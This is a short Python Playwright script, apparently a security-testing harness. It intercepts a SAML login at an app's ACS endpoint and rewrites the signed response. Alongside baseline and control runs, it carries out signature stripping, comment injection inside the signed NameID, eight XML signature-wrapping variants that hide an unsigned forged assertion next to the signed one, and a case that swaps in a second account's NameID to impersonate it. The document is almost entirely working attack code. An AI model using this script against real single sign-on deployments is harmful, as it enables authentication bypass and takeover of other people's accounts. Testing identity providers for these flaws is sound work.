# One sign-in, the message changed on its way to the app. START, ACS, CASE, MARK, OTHER (NameID of the second account)
import base64, copy, secrets, time
from lxml import etree
from urllib.parse import parse_qsl, urlencode
S, D, P = "{urn:oasis:names:tc:SAML:2.0:assertion}", "{http://www.w3.org/2000/09/xmldsig#}", "{urn:oasis:names:tc:SAML:2.0:protocol}"
def edit(a): a.find(".//" + S + "Attribute[@Name='displayName']/" + S + "AttributeValue").text = MARK
def unsigned(e):
    e = copy.deepcopy(e); e.remove(e.find(D + "Signature")); return e
def fresh(e): e.set("ID", "_" + secrets.token_hex(16)); return e
def change(xml):
    root = etree.fromstring(xml); orig = root.find(S + "Assertion"); sig = root.find(".//" + D + "Signature")
    if CASE == "baseline": return xml
    if CASE == "control": edit(orig)
    if CASE == "stripped": sig.getparent().remove(sig)
    if CASE == "comment":                                 # inside the signed NameID
        n = orig.find(".//" + S + "NameID"); c = etree.Comment(""); c.tail = n.text[3:]; n.text = n.text[:3]; n.append(c)
    if CASE in ("1", "2"):                                # the Response is signed
        real = unsigned(root); fresh(root); edit(orig)
        sig.append(real) if CASE == "1" else sig.addprevious(real)
    if CASE in ("3", "4", "other"):
        forged = fresh(unsigned(orig)); edit(forged)
        if CASE == "other": forged.find(".//" + S + "NameID").text = OTHER
        if CASE != "4": orig.addprevious(forged)
        else: root.append(forged); forged.append(orig)
    if CASE in ("5", "6", "8"):                           # the assertion in place is forged and keeps the signature
        real = unsigned(orig); fresh(orig); edit(orig)
        if CASE == "5": root.append(real)
        if CASE == "6": sig.append(real)
        if CASE == "8": etree.SubElement(sig, D + "Object").append(real)
    if CASE == "7":                                       # the same ID, in front
        forged = unsigned(orig); edit(forged); ext = etree.Element(P + "Extensions"); ext.append(forged); orig.addprevious(ext)
    return etree.tostring(root)
def on_acs(route):
    form = dict(parse_qsl(route.request.post_data, keep_blank_values=True))
    form["SAMLResponse"] = base64.b64encode(change(base64.b64decode(form["SAMLResponse"]))).decode()
    route.continue_(post_data=urlencode(form))
ctx = browser.new_context(storage_state="/tmp/fed-RUN-saml.json")
ctx.route(ACS, on_acs); g = ctx.new_page(); answer = []
g.on("response", lambda r: answer.append(r.status) if r.url == ACS else None)
with g.expect_response(ACS): g.goto(START)
time.sleep(2); g.wait_for_load_state(); t = g.inner_text("body")          # an app may redirect after its ACS
print(CASE, answer, "marker shown" if MARK in t else "no marker", "|", " ".join(t.split())[:600])
